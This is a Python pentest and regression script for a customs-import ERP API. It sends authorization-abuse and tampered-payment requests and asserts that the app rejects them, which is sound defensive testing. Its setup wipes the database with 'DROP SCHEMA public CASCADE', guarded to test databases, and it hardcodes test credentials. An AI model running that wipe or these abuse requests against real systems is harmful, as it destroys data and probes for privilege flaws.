"""Pruebas de seguridad y regresión del ERP contra PostgreSQL."""
import os, sys, time, io, datetime, subprocess, concurrent.futures
from decimal import Decimal

# ==========================================
# 1. VALIDACIÓN DE SEGURIDAD Y ENTORNO
# ==========================================
TEST_DATABASE_URL = os.environ.get("TEST_DATABASE_URL")
if not TEST_DATABASE_URL:
    print("❌ ERROR FATAL: La variable TEST_DATABASE_URL no está definida.", file=sys.stderr)
    sys.exit(1)

# Validar que el nombre de la base de datos contenga obligatoriamente 'test'
db_name = TEST_DATABASE_URL.rsplit("/", 1)[-1].split("?")[0].lower()
if "test" not in db_name:
    print(f"❌ ERROR DE SEGURIDAD: La base de datos '{db_name}' en TEST_DATABASE_URL no contiene 'test'. Abortando inmediatamente.", file=sys.stderr)
    sys.exit(1)

# Asignar DATABASE_URL antes de importar models/main (evita que load_dotenv use el .env real)
os.environ["DATABASE_URL"] = TEST_DATABASE_URL
os.environ["SECRET_KEY"] = "test-secret-key-only-for-pentest-0123456789abcdef"
# Las pruebas validan la configuración de PRODUCCIÓN: Swagger apagado aunque el .env de desarrollo lo active
os.environ["ENABLE_DOCS"] = "false"

# REPO como la raíz del proyecto (carpeta padre de tests/)
REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if REPO not in sys.path:
    sys.path.insert(0, REPO)
os.chdir(REPO)

# ==========================================
# 2. LIMPIEZA DE ESQUEMA Y MIGRACIONES ALEMBIC
# ==========================================
from sqlalchemy import create_engine, text

print(f"[SEGURIDAD] Conectando a base de pruebas: {db_name}")
engine_clean = create_engine(TEST_DATABASE_URL, isolation_level="AUTOCOMMIT")
with engine_clean.connect() as conn:
    print("[LIMPIEZA] Ejecutando: DROP SCHEMA public CASCADE; CREATE SCHEMA public;")
    conn.execute(text("DROP SCHEMA public CASCADE; CREATE SCHEMA public;"))
engine_clean.dispose()

def _ejecutar(paso, args):
    r = subprocess.run([sys.executable, *args], cwd=REPO, capture_output=True, text=True, env=os.environ)
    if r.returncode != 0:
        print("\n" + "=" * 70)
        print(f"❌ FALLÓ: {paso}")
        print((r.stderr or r.stdout).strip())
        print("=" * 70 + "\n")
        sys.exit(2)
    print(f"✅ {paso}")
    return (r.stdout or "") + (r.stderr or "")

# a) Base vacía -> esquema completo + marca en la última migración (receta oficial de Alembic)
_ejecutar("[INIT_DB] scripts/init_db.py (create_all + alembic stamp head)", ["scripts/init_db.py", "--url", TEST_DATABASE_URL])
# b) La cadena de migraciones debe quedar sin pendientes (verifica que 'head' es único y coherente)
_ejecutar("[ALEMBIC] alembic upgrade head (debe ser no-op)", ["-m", "alembic", "upgrade", "head"])
# c) Los modelos deben coincidir con el esquema creado (detecta columnas sin migración en models.py)
_ejecutar("[ALEMBIC] alembic check (models.py == esquema)", ["-m", "alembic", "check"])

# ==========================================
# 3. CARGA DE LA APLICACIÓN Y TESTCLIENT
# ==========================================
import models, main
from database import SessionLocal
from security import create_access_token, get_password_hash
from dependencies import limiter
from fastapi.testclient import TestClient

c = TestClient(main.app)
R = []

def res(id_, titulo, vulnerable, evidencia):
    R.append((id_, titulo, vulnerable, evidencia))
    print(f"[{'VULNERABLE' if vulnerable else 'OK        '}] {id_} {titulo}\n      -> {evidencia}")

db = SessionLocal()
for i, n in [(1, "Admin"), (2, "Logistica"), (3, "Tesoreria"), (4, "Auditor")]:
    db.add(models.CatRol(id_rol=i, nombre=n))
db.flush()
users = {}
for i, n in [(1, "admin"), (2, "logi"), (3, "teso"), (4, "audi")]:
    u = models.Usuario(id_rol=i, username=n, email=f"{n}@x.test", hashed_password=get_password_hash("Clave123!"), is_active=True)
    db.add(u); db.flush(); users[n] = u.id_usuario
imp = models.CatImportador(nombre="IMP A", ruc="20000000001"); imp2 = models.CatImportador(nombre="IMP B", ruc="20000000002")
prov = models.CatProveedor(nombre="SUNAT", categoria="ESTADO_O_TRIBUTO")
banco = models.CatBanco(nombre="BCP")
doc = models.CatalogoDocumentoPago(nombre_documento="FACTURA", multiplicador_financiero=1)
c_trib = models.CatConceptoPago(nombre="TRIBUTOS", clase_aduanera="TRIBUTO"); c_perc = models.CatConceptoPago(nombre="PERCEPCION", clase_aduanera="PERCEPCION"); c_otro = models.CatConceptoPago(nombre="FLETE LOCAL")
db.add_all([imp, imp2, prov, banco, doc, c_trib, c_perc, c_otro]); db.commit()

def tok(n):
    u = db.query(models.Usuario).filter_by(username=n).first()
    return {"Authorization": "Bearer " + create_access_token({"sub": n, "id_rol": u.id_rol, "id_usuario": u.id_usuario})}
H = {n: tok(n) for n in users}

def mk_maestro(fact, tipo="DEFINITIVO"):
    r = c.post("/maestros/", json={"numero_factura": fact, "id_importador": imp.id_importador, "tipo_valor": tipo}, headers=H["logi"]); return r.json()["id_maestro"]
_NUMEROS_DAM = {}
def num_dam(etiqueta):
    """N° de DAM válido y estable para cada etiqueta de prueba ("DAM-V01" -> "118-2026-10-000001")."""
    return _NUMEROS_DAM.setdefault(etiqueta, f"118-2026-10-{len(_NUMEROS_DAM) + 1:06d}")
def mk_dam(idm, num, canal="VERDE"):
    r = c.post("/dams/", json={"id_maestro": idm, "numero_de_dam": num_dam(num), "canal_control": canal}, headers=H["logi"]); return r.json()["id_dam"]
_SUFIJOS_CDA = {}
def cda_para(idd, etiqueta):
    """C.D.A. válido y estable para una etiqueta de prueba: la DAM del gasto (año de 2 dígitos) + un sufijo propio."""
    db.expire_all(); numero = db.get(models.DetalleDam, idd).numero_de_dam   # 118-2026-10-000001
    aduana, anio, regimen, correlativo = numero.split("-")
    sufijo = _SUFIJOS_CDA.setdefault(etiqueta, len(_SUFIJOS_CDA) + 1)
    return f"{aduana}-{anio[2:]}-{regimen}-{correlativo}-{sufijo}-1-01"
def mk_gasto(idd, concepto, monto, moneda="USD", doc_n=None):
    # Los gastos del Estado (tributos, percepción, OMC) llevan C.D.A.: la etiqueta de prueba se convierte en uno
    clase = db.get(models.CatConceptoPago, concepto).clase_aduanera
    if doc_n and clase not in (None, "NINGUNA"):
        doc_n = cda_para(idd, doc_n)
    r = c.post("/gastos/", json={"id_dam": idd, "id_concepto": concepto, "id_proveedor": prov.id_proveedor, "id_tipo_doc": doc.id_tipo_doc,
                                  "monto_original": str(monto), "moneda": moneda, "numero_documento": doc_n}, headers=H["logi"])
    return r.json()["id_gasto"]
def mk_voucher(monto, moneda="USD", importador=None, num="OP1"):
    r = c.post("/vouchers/", json={"banco_id": banco.id_banco, "id_importador": importador or imp.id_importador, "numero_operacion": num,
                                    "monto_total": str(monto), "moneda": moneda, "fecha_transferencia": str(datetime.date.today())}, headers=H["teso"])
    return r.json()
def pagar(gasto, voucher, importe, origen, moneda="USD", tc="1.00", who="teso", extra=None):
    body = {"id_gasto": gasto, "voucher_id": voucher, "moneda": moneda, "importe": str(importe), "tipo_cambio": str(tc), "monto_moneda_origen": str(origen)}
    return c.post("/pagos/", json=body, headers={**H[who], **(extra or {})})
def voucher(idv):
    db.expire_all(); return db.get(models.VoucherBancario, idv)
def dam(idd):
    db.expire_all(); return db.get(models.DetalleDam, idd)
def gasto(idg):
    db.expire_all(); return db.get(models.RegistroGasto, idg)

def chk(id_, titulo, cond, evid):
    R.append((id_, titulo, cond, evid))
    print(f"[{'PASA ' if cond else 'FALLA'}] {id_} {titulo}\n      -> {evid}")

def pagar2(gasto_, voucher_, importe, moneda="USD", tc="1.00", who="teso", cruzada=False, origen=None, extra=None):
    body = {"id_gasto": gasto_, "voucher_id": voucher_, "moneda": moneda, "importe": str(importe), "tipo_cambio": str(tc),
            "pago_moneda_cruzada": cruzada, "monto_moneda_origen": (str(origen) if origen is not None else None)}
    return c.post("/pagos/", json=body, headers={**H[who], **(extra or {})})

def det(r):
    try:
        return str(r.json().get("detail", ""))[:110]
    except Exception:
        return r.text[:110]

print("\n=========== A) ATAQUES CRÍTICOS (deben ser RECHAZADOS) ===========")
m = mk_maestro("F-V01"); d = mk_dam(m, "DAM-V01", "ROJO")
r = c.put(f"/dams/{d}", json={"estado_dam": "CON LEVANTE", "aforo_realizado": True}, headers=H["audi"])
chk("V01a", "Auditor no puede tocar DAMs", r.status_code == 403 and dam(d).estado_dam == "NUMERADA / EN EVALUACIÓN", f"{r.status_code} estado={dam(d).estado_dam}")
r = c.put(f"/dams/{d}", json={"estado_dam": "CON LEVANTE"}, headers=H["logi"])
chk("V01b", "Logística no puede saltar NUMERADA -> CON LEVANTE", r.status_code == 400, f"{r.status_code} {det(r)}")
r = c.post("/dams/", json={"id_maestro": m, "numero_de_dam": num_dam("DAM-V01-B"), "estado_dam": "CON LEVANTE", "aforo_realizado": True, "fecha_levante": "2026-01-01"}, headers=H["logi"])
chk("V01c", "Crear DAM ignora estado/aforo/fecha_levante enviados", r.status_code == 200 and r.json()["estado_dam"] == "NUMERADA / EN EVALUACIÓN" and not r.json()["aforo_realizado"], f"{r.status_code} {r.json().get('estado_dam')}")

m = mk_maestro("F-V02"); d = mk_dam(m, "DAM-V02"); g = mk_gasto(d, c_trib.id_concepto, 5000)
r = c.post("/pagos/", json={"id_gasto": g, "moneda": "USD", "importe": "5000", "tipo_cambio": "1", "monto_moneda_origen": "5000"}, headers=H["teso"])
chk("V02", "Pago sin voucher rechazado", r.status_code == 422 and gasto(g).estado_pago == "PENDIENTE", f"{r.status_code} gasto={gasto(g).estado_pago}")

m = mk_maestro("F-V03"); d = mk_dam(m, "DAM-V03"); g = mk_gasto(d, c_otro.id_concepto, 100); v = mk_voucher(100, num="OP-V03")
r = pagar2(g, v["id_voucher"], "0.01", cruzada=True, origen="-50000")
r2 = pagar2(g, v["id_voucher"], "-5")
chk("V03", "Montos negativos rechazados", r.status_code == 422 and r2.status_code == 422 and voucher(v["id_voucher"]).saldo_disponible == Decimal("100.00"), f"{r.status_code}/{r2.status_code} saldo={voucher(v['id_voucher']).saldo_disponible}")

m = mk_maestro("F-V04"); d = mk_dam(m, "DAM-V04"); g = mk_gasto(d, c_otro.id_concepto, 1000); v = mk_voucher(1000, num="OP-V04")
r = c.post("/pagos/", json={"id_gasto": g, "voucher_id": v["id_voucher"], "moneda": "USD", "importe": "1000", "tipo_cambio": "1", "monto_moneda_origen": "0.01"}, headers=H["teso"])
chk("V04a", "monto_moneda_origen del cliente ignorado sin cruzada (débito real = 1000)", r.status_code == 200 and voucher(v["id_voucher"]).saldo_disponible == Decimal("0.00"), f"{r.status_code} saldo={voucher(v['id_voucher']).saldo_disponible}")
m = mk_maestro("F-V04b"); d = mk_dam(m, "DAM-V04b"); g = mk_gasto(d, c_otro.id_concepto, 1000); v = mk_voucher(1000, num="OP-V04b")
r = pagar2(g, v["id_voucher"], 1000, cruzada=True, origen="0.01")
chk("V04b", "Débito cruzado muy por debajo del teórico rechazado", r.status_code == 400, f"{r.status_code} {det(r)}")

m = mk_maestro("F-V05"); d = mk_dam(m, "DAM-V05"); g = mk_gasto(d, c_otro.id_concepto, 1000); v = mk_voucher(10, "PEN", num="OP-V05")
r = pagar2(g, v["id_voucher"], 10, "PEN", "0.01")
chk("V05a", "TC 0.01 rechazado (banda 2.50-5.50)", r.status_code == 400, f"{r.status_code} {det(r)}")
db.add(models.HistorialTipoCambio(fecha=datetime.date.today(), precio_compra=Decimal("3.74"), precio_venta=Decimal("3.75"))); db.commit()
r = pagar2(g, v["id_voucher"], 10, "PEN", "4.50")
chk("V05b", "TC fuera de +-5% del oficial SUNAT del día rechazado", r.status_code == 400, f"{r.status_code} {det(r)}")

m = mk_maestro("F-V06"); d = mk_dam(m, "DAM-V06"); g = mk_gasto(d, c_otro.id_concepto, 100); v = mk_voucher(100, num="OP-V06")
p = pagar2(g, v["id_voucher"], 100).json()
r1 = c.put(f"/pagos/{p['id_pago']}", json={"monto_moneda_origen": "90000"}, headers=H["audi"])
r2 = c.put(f"/pagos/{p['id_pago']}", json={"monto_moneda_origen": "90000"}, headers=H["teso"])
r3 = c.put(f"/pagos/{p['id_pago']}", json={"id_gasto": 1}, headers=H["admin"])
chk("V06/V07", "Edición financiera de pagos bloqueada (auditor 403, tesorería/admin 422)", (r1.status_code, r2.status_code, r3.status_code) == (403, 422, 422), f"{r1.status_code}/{r2.status_code}/{r3.status_code}")

m = mk_maestro("F-V08"); d = mk_dam(m, "DAM-V08"); g = mk_gasto(d, c_otro.id_concepto, 100); v = mk_voucher(100, num="OP-V08")
a = c.put(f"/gastos/{g}", json={"monto_original": "1"}, headers=H["audi"]).status_code
b = c.put(f"/vouchers/{v['id_voucher']}", json={"monto_total": "999999"}, headers=H["audi"]).status_code
t = c.put(f"/gastos/{g}", json={"monto_original": "1"}, headers=H["teso"]).status_code
chk("V08 (parcial)", "Auditor no edita gastos ni vouchers; Tesorería no cambia montos de gastos", (a, b, t) == (403, 403, 403), f"{a}/{b}/{t}")

m = mk_maestro("F-V11"); d = mk_dam(m, "DAM-V11"); g = mk_gasto(d, c_otro.id_concepto, 100); g2 = mk_gasto(d, c_otro.id_concepto, 300, doc_n="X-9"); v = mk_voucher(1000, num="OP-V11")
r1 = pagar2(g, v["id_voucher"], 50, extra={"Idempotency-Key": "k-1"}); r2 = pagar2(g2, v["id_voucher"], 300, who="admin", extra={"Idempotency-Key": "k-1"})
chk("V11", "Idempotency-Key aislada por usuario (el pago del 2do usuario se procesa)", r2.status_code == 200 and r2.json()["id_gasto"] == g2 and gasto(g2).estado_pago == "PAGADO", f"2do -> gasto {r2.json().get('id_gasto')} {gasto(g2).estado_pago}")

print("\n=========== B) REGRESIÓN: FLUJOS LEGÍTIMOS (deben FUNCIONAR) ===========")
m = mk_maestro("F-R1"); d = mk_dam(m, "DAM-R1", "VERDE")
gt = mk_gasto(d, c_trib.id_concepto, 5000, doc_n="T-R1"); gp = mk_gasto(d, c_perc.id_concepto, 800, doc_n="P-R1"); v = mk_voucher(6000, num="OP-R1")
chk("R1a", "Proforma registrada -> PENDIENTE PAGO PROFORMA", dam(d).estado_dam == "PENDIENTE PAGO PROFORMA", dam(d).estado_dam)
a = pagar2(gt, v["id_voucher"], 5000); b = pagar2(gp, v["id_voucher"], 800)
chk("R1b", "Canal VERDE: pagar proforma con voucher -> CON LEVANTE y voucher descontado exacto", a.status_code == b.status_code == 200 and dam(d).estado_dam == "CON LEVANTE" and voucher(v["id_voucher"]).saldo_disponible == Decimal("200.00"), f"DAM={dam(d).estado_dam} saldo={voucher(v['id_voucher']).saldo_disponible}")
r = c.put(f"/maestros/{m}", json={"status_llegada": "EN ALMACÉN", "fecha_recepcion_almacen": str(datetime.date.today())}, headers=H["logi"])
db.expire_all(); est = db.get(models.MaestroImportacion, m).estado_documentario
chk("R1c", "Ingreso a almacén -> ATE. TOTAL", est == "ATE. TOTAL", est)
r = c.put(f"/dams/{d}", json={"serie": "X"}, headers=H["logi"])
chk("R1d", "DAM de contenedor en ATE. TOTAL bloqueada para Logística", r.status_code == 403, str(r.status_code))

m = mk_maestro("F-R2"); d = mk_dam(m, "DAM-R2", "ROJO")
gt = mk_gasto(d, c_trib.id_concepto, 100, doc_n="T-R2"); gp = mk_gasto(d, c_perc.id_concepto, 10, doc_n="P-R2")
pagar2(gt, v["id_voucher"], 100); pagar2(gp, v["id_voucher"], 10)
chk("R2a", "Canal ROJO: tras proforma -> PENDIENTE DE AFORO", dam(d).estado_dam == "PENDIENTE DE AFORO", dam(d).estado_dam)
r = c.put(f"/dams/{d}", json={"estado_dam": "CON LEVANTE"}, headers=H["logi"])
chk("R2b", "Botón 'Aforo Conforme' -> CON LEVANTE + aforo_realizado", r.status_code == 200 and dam(d).estado_dam == "CON LEVANTE" and dam(d).aforo_realizado, f"{r.status_code} {dam(d).estado_dam} aforo={dam(d).aforo_realizado}")
db.expire_all(); log = db.query(models.AuditLog).filter_by(accion="CAMBIO ESTADO DAM").order_by(models.AuditLog.id_log.desc()).first()
chk("R2c", "Cambio de estado DAM queda en bitácora", log is not None and "PENDIENTE DE AFORO" in log.detalles, log.detalles if log else "sin log")
r = c.put(f"/dams/{d}", json={"numero_de_dam": num_dam("DAM-R2"), "serie": "S1", "canal_control": "ROJO", "estado_dam": "CON LEVANTE"}, headers=H["logi"])
chk("R2d", "Guardar formulario completo de DAM (estado sin cambios) sigue funcionando", r.status_code == 200, str(r.status_code))

m = mk_maestro("F-R3", "GARANTIZADO")
rd = c.post("/dams/", json={"id_maestro": m, "numero_de_dam": num_dam("DAM-R3"), "canal_control": "ROJO", "monto_valor_provisional_usd": "100"}, headers=H["logi"]); d = rd.json()["id_dam"]
gt = mk_gasto(d, c_trib.id_concepto, 10, doc_n="T-R3"); gp = mk_gasto(d, c_perc.id_concepto, 10, doc_n="P-R3"); v = mk_voucher(100, num="OP-R3")
pagar2(gt, v["id_voucher"], 10); pagar2(gp, v["id_voucher"], 10)
s = [c.put(f"/dams/{d}", json={"estado_dam": e}, headers=H["logi"]).status_code for e in ["OBSERVADA / NOTIFICADA", "CON LEVANTE (GARANTÍA ACTIVA)", "EN REVISIÓN OMC (POST-LEVANTE)", "GARANTÍA CERRADA / LIQUIDADA"]]
chk("R3", "Flujo GARANTIZADO (observación -> garantía -> OMC -> liquidada)", s == [200, 200, 200, 200] and dam(d).estado_dam == "GARANTÍA CERRADA / LIQUIDADA", f"{s} {dam(d).estado_dam}")

m = mk_maestro("F-R4"); d = mk_dam(m, "DAM-R4"); g = mk_gasto(d, c_otro.id_concepto, 375, "PEN"); v = mk_voucher(1000, "PEN", num="OP-R4")
r = pagar2(g, v["id_voucher"], 375, "PEN", "3.75")
chk("R4", "Gasto PEN con voucher PEN descuenta S/ 375 (antes descontaba 100 = 375/3.75)", r.status_code == 200 and voucher(v["id_voucher"]).saldo_disponible == Decimal("625.00"), f"saldo={voucher(v['id_voucher']).saldo_disponible}")

m = mk_maestro("F-R5"); d = mk_dam(m, "DAM-R5"); g = mk_gasto(d, c_otro.id_concepto, 1000, "USD"); v = mk_voucher(10000, "PEN", num="OP-R5")
r = pagar2(g, v["id_voucher"], "3754.30", "PEN", "3.7543")
pg = r.json()
chk("R5", "Gasto USD desde voucher PEN con TC 3.7543 (4 decimales conservados)", r.status_code == 200 and gasto(g).estado_pago == "PAGADO" and str(pg.get("tipo_cambio_aplicado")).startswith("3.7543"), f"{r.status_code} {gasto(g).estado_pago} tc_aplicado={pg.get('tipo_cambio_aplicado')} saldo={voucher(v['id_voucher']).saldo_disponible}")

m = mk_maestro("F-R5B"); d = mk_dam(m, "DAM-R5B"); g = mk_gasto(d, c_otro.id_concepto, "12566.00", "USD"); v = mk_voucher("43691.98", "PEN", num="OP-R5B")
ayer_r5b = str(datetime.date.today() - datetime.timedelta(days=1))
c.put("/tipo-cambio/", json={"fecha": ayer_r5b, "precio_compra": "3.470", "precio_venta": "3.477"}, headers=H["teso"])
r_5b = c.post("/pagos/", json={"id_gasto": g, "voucher_id": v["id_voucher"], "moneda": "PEN", "importe": "43691.98", "tipo_cambio": "3.477", "fecha_pago": ayer_r5b}, headers=H["teso"])
lista_5b = c.get("/pagos/", params={"search": "OP-R5B"}, headers=H["teso"]).json().get("data", [])
vp_5b = c.get(f"/vouchers/{v['id_voucher']}/pagos", headers=H["teso"]).json()
chk("R5b", "Gasto USD 12566 pagado en PEN 43691.98 al TC SUNAT 3.477 cierra a 0 y expone TC 3.477 sin redondear a 3.48",
    r_5b.status_code == 200 and gasto(g).estado_pago == "PAGADO" and voucher(v["id_voucher"]).saldo_disponible == Decimal("0.00")
    and bool(lista_5b) and str(lista_5b[0].get("tipo_cambio")).startswith("3.477")
    and bool(vp_5b) and str(vp_5b[0].get("tipo_cambio")).startswith("3.477"),
    f"{r_5b.status_code} {gasto(g).estado_pago} lista_tc={lista_5b[0].get('tipo_cambio') if lista_5b else None} vp_tc={vp_5b[0].get('tipo_cambio') if vp_5b else None}")

m = mk_maestro("F-R6"); d = mk_dam(m, "DAM-R6"); g = mk_gasto(d, c_otro.id_concepto, 100, "USD"); v = mk_voucher(1000, "PEN", num="OP-R6")
r = pagar2(g, v["id_voucher"], 100, "USD", "3.75", cruzada=True, origen="380.00")
pg = r.json()
chk("R6", "Moneda cruzada: USD 100 al 3.75 con débito bancario S/ 380 -> diferencia S/ 5", r.status_code == 200 and Decimal(str(pg.get("gasto_financiero_tc"))) == Decimal("5.00") and voucher(v["id_voucher"]).saldo_disponible == Decimal("620.00"), f"{r.status_code} dif={pg.get('gasto_financiero_tc')} saldo={voucher(v['id_voucher']).saldo_disponible} {det(r) if r.status_code != 200 else ''}")

m = mk_maestro("F-R7"); d = mk_dam(m, "DAM-R7"); g = mk_gasto(d, c_otro.id_concepto, "100.03"); v = mk_voucher(1000, num="OP-R7")
r = pagar2(g, v["id_voucher"], "100.00")
db.expire_all(); zd = db.query(models.RegistroPago).filter_by(id_gasto=g, es_ajuste_sistema=True).first()
chk("R7", "Ajuste ZD por centavos sigue cerrando el gasto", r.status_code == 200 and gasto(g).estado_pago == "PAGADO" and zd is not None, f"{gasto(g).estado_pago} zd={'sí' if zd else 'no'}")

# R7b: anular el pago principal revierte también el ajuste de centavos, devuelve el dinero y deja respaldo de ambos
id_pago_r7 = r.json()["id_pago"]; id_zd_r7 = zd.id_pago if zd else None
r_an = c.request("DELETE", f"/pagos/{id_pago_r7}", json={"motivo": "Prueba R7b: anulación con ajuste de centavos"}, headers=H["teso"])
db.expire_all()
quedan = db.query(models.RegistroPago).filter_by(id_gasto=g).count()
respaldos = db.query(models.PagoEliminado).filter(models.PagoEliminado.id_gasto == g).count()
chk("R7b", "Anular el pago revierte el ajuste ZD, devuelve el saldo al voucher, deja 2 respaldos y el gasto vuelve a PENDIENTE",
    r_an.status_code == 200 and quedan == 0 and respaldos == 2 and voucher(v["id_voucher"]).saldo_disponible == Decimal("1000.00") and gasto(g).estado_pago == "PENDIENTE" and id_zd_r7 is not None,
    f"{r_an.status_code} quedan={quedan} respaldos={respaldos} saldo={voucher(v['id_voucher']).saldo_disponible} estado={gasto(g).estado_pago}")

m = mk_maestro("F-R8"); d = mk_dam(m, "DAM-R8"); g = mk_gasto(d, c_otro.id_concepto, 200); v = mk_voucher(500, num="OP-R8")
p = pagar2(g, v["id_voucher"], 200).json()
rd = c.request("DELETE", f"/pagos/{p['id_pago']}", json={"motivo": "anulación de prueba"}, headers=H["teso"])
chk("R8", "Anular pago devuelve exactamente el débito al voucher", rd.status_code == 200 and voucher(v["id_voucher"]).saldo_disponible == Decimal("500.00") and gasto(g).estado_pago == "PENDIENTE", f"saldo={voucher(v['id_voucher']).saldo_disponible} gasto={gasto(g).estado_pago}")

m = mk_maestro("F-R9"); d = mk_dam(m, "DAM-R9"); g = mk_gasto(d, c_otro.id_concepto, 200); v = mk_voucher(500, num="OP-Z1")
a = pagar2(g, v["id_voucher"], 50, extra={"Idempotency-Key": "doble-clic"}); b = pagar2(g, v["id_voucher"], 50, extra={"Idempotency-Key": "doble-clic"})
chk("R9", "Doble clic con misma clave = un solo cobro", a.json()["id_pago"] == b.json()["id_pago"] and voucher(v["id_voucher"]).saldo_disponible == Decimal("450.00"), f"saldo={voucher(v['id_voucher']).saldo_disponible}")

a = c.put(f"/gastos/{g}", json={"observaciones": "nota de tesorería"}, headers=H["teso"]).status_code
nuevo = pagar2(g, v["id_voucher"], 10).json()["id_pago"]
b = c.put(f"/pagos/{nuevo}", json={"fecha_pago": "2026-11-01"}, headers=H["teso"]).status_code
chk("R10", "Tesorería edita observaciones de gasto y fecha de pago", (a, b) == (200, 200), f"{a}/{b}")

r = c.get("/pagos/", headers=H["audi"]); r2 = c.get("/gastos/", headers=H["audi"])
chk("R11", "Listados de pagos y gastos siguen respondiendo (Auditor lee)", r.status_code == r2.status_code == 200, f"{r.status_code}/{r2.status_code}")

print("\n=========== C) HALLAZGOS ALTOS / MEDIOS (fase 2) ===========")
# V08: matriz RBAC
m = mk_maestro("F-N1")
cods = {
    "audi POST /maestros": c.post("/maestros/", json={"numero_factura": "F-AUDI-N"}, headers=H["audi"]).status_code,
    "audi PUT /maestros": c.put(f"/maestros/{m}", json={"tipo_valor": "GARANTIZADO"}, headers=H["audi"]).status_code,
    "teso PUT /maestros": c.put(f"/maestros/{m}", json={"n_cont_fisico": "X"}, headers=H["teso"]).status_code,
    "audi POST /bancos": c.post("/bancos/", json={"nombre": "BANCO FALSO"}, headers=H["audi"]).status_code,
    "audi PUT /conceptos": c.put(f"/conceptos/{c_otro.id_concepto}", json={"nombre": "TRIBUTOS FALSOS"}, headers=H["audi"]).status_code,
    "audi DELETE /importadores": c.request("DELETE", f"/importadores/{imp2.id_importador}", headers=H["audi"]).status_code,
    "audi PUT /tipos-documento": c.put(f"/tipos-documento/{doc.id_tipo_doc}", json={"multiplicador_financiero": -1}, headers=H["audi"]).status_code,
    "teso PUT /conceptos": c.put(f"/conceptos/{c_otro.id_concepto}", json={"descripcion": "x"}, headers=H["teso"]).status_code,
    "logi POST /bancos": c.post("/bancos/", json={"nombre": "BANCO LOGI"}, headers=H["logi"]).status_code,
}
ok_esperado = {
    "logi POST /proveedores": c.post("/proveedores/", json={"nombre": "PROV LOGI"}, headers=H["logi"]).status_code,
    "teso POST /bancos": c.post("/bancos/", json={"nombre": "BANCO TESO"}, headers=H["teso"]).status_code,
    "logi PUT /conceptos": c.put(f"/conceptos/{c_otro.id_concepto}", json={"descripcion": "ok"}, headers=H["logi"]).status_code,
    "audi GET /bancos": c.get("/bancos/", headers=H["audi"]).status_code,
}
chk("V08", "Matriz RBAC: Auditor sin escritura; cada rol solo en su ámbito",
    all(v == 403 for v in cods.values()) and all(v == 200 for v in ok_esperado.values()),
    f"denegados={[k for k, v in cods.items() if v == 403].__len__()}/{len(cods)} {cods if not all(v == 403 for v in cods.values()) else ''} permitidos={ok_esperado}")

# V12: bloqueo optimista
m = mk_maestro("F-N2")
ver = c.get("/maestros/", params={"search": "F-N2"}, headers=H["logi"]).json()["data"][0]["version"]
a = c.put(f"/maestros/{m}", json={"n_cont_fisico": "USUARIA-A", "version": ver}, headers=H["logi"])
b = c.put(f"/maestros/{m}", json={"n_cont_fisico": "USUARIA-B (vieja)", "version": ver}, headers=H["admin"])
cc = c.put(f"/maestros/{m}", json={"n_cont_fisico": "USUARIA-B (recargó)", "version": a.json()["version"]}, headers=H["admin"])
chk("V12", "Versión obsoleta -> 409; versión vigente -> 200", (a.status_code, b.status_code, cc.status_code) == (200, 409, 200), f"{a.status_code}/{b.status_code}/{cc.status_code} final={cc.json().get('n_cont_fisico')}")

v = mk_voucher(500, num="OP-N3"); vver = v["version"]
gN3 = mk_gasto(mk_dam(mk_maestro("F-N3"), "DAM-N3"), c_otro.id_concepto, 10)
pagar2(gN3, v["id_voucher"], 10)  # el pago incrementa la versión del voucher
r = c.put(f"/vouchers/{v['id_voucher']}", json={"numero_operacion": "OP-N3-EDIT", "version": vver}, headers=H["teso"])
chk("V12b", "Voucher editado con versión anterior a un pago -> 409", r.status_code == 409, f"{r.status_code}")

# V09: voucher duplicado
d1 = mk_voucher(100, num="OP-DUP-N"); r = c.post("/vouchers/", json={"banco_id": banco.id_banco, "id_importador": imp.id_importador, "numero_operacion": " op-dup-n ", "monto_total": "100", "moneda": "USD", "fecha_transferencia": str(datetime.date.today())}, headers=H["teso"])
banco2 = c.post("/bancos/", json={"nombre": "INTERBANK"}, headers=H["teso"]).json()["id_banco"]
r2 = c.post("/vouchers/", json={"banco_id": banco2, "id_importador": imp.id_importador, "numero_operacion": "OP-DUP-N", "monto_total": "100", "moneda": "USD", "fecha_transferencia": str(datetime.date.today())}, headers=H["teso"])
r3 = c.post("/vouchers/", json={"banco_id": banco.id_banco, "id_importador": imp.id_importador, "numero_operacion": "OP-FUT", "monto_total": "100", "moneda": "USD", "fecha_transferencia": "2099-01-01"}, headers=H["teso"])
chk("V09", "Mismo N° operación en mismo banco rechazado (ignora mayúsculas/espacios); otro banco OK; fecha futura rechazada",
    (r.status_code, r2.status_code, r3.status_code) == (400, 200, 400), f"{r.status_code}/{r2.status_code}/{r3.status_code}")

# V14: Logística no revierte pagos
m = mk_maestro("F-N5"); d = mk_dam(m, "DAM-N5"); g = mk_gasto(d, c_otro.id_concepto, 100); v = mk_voucher(100, num="OP-N5"); pagar2(g, v["id_voucher"], 100)
a = c.request("DELETE", f"/gastos/{g}?forzar_reversion_pagos=true", json={"motivo": "logistica borra pagos"}, headers=H["logi"])
b = c.request("DELETE", f"/gastos/{g}?forzar_reversion_pagos=true", json={"motivo": "admin autoriza reversion"}, headers=H["admin"])
chk("V14", "Logística no puede revertir pagos (403); Admin sí (200) y el voucher recupera saldo", (a.status_code, b.status_code) == (403, 200) and voucher(v["id_voucher"]).saldo_disponible == Decimal("100.00"), f"{a.status_code}/{b.status_code} saldo={voucher(v['id_voucher']).saldo_disponible}")

# V13: candados ATE. TOTAL + fecha de recepción
m = mk_maestro("F-N6"); d = mk_dam(m, "DAM-N6", "VERDE")
gt = mk_gasto(d, c_trib.id_concepto, 10, doc_n="T-N6"); gp = mk_gasto(d, c_perc.id_concepto, 10, doc_n="P-N6"); v = mk_voucher(100, num="OP-N6")
pt = pagar2(gt, v["id_voucher"], 10).json(); pagar2(gp, v["id_voucher"], 10)
sin_fecha = c.put(f"/maestros/{m}", json={"status_llegada": "EN ALMACÉN"}, headers=H["logi"]).status_code
c.put(f"/maestros/{m}", json={"status_llegada": "EN ALMACÉN", "fecha_recepcion_almacen": str(datetime.date.today())}, headers=H["logi"])
db.expire_all(); est = db.get(models.MaestroImportacion, m).estado_documentario
dp = c.request("DELETE", f"/pagos/{pt['id_pago']}", json={"motivo": "intento en ATE TOTAL"}, headers=H["teso"]).status_code
dg = c.request("DELETE", f"/gastos/{gt}", json={"motivo": "intento en ATE TOTAL"}, headers=H["logi"]).status_code
dd = c.request("DELETE", f"/dams/{d}", json={"motivo": "intento en ATE TOTAL"}, headers=H["logi"]).status_code
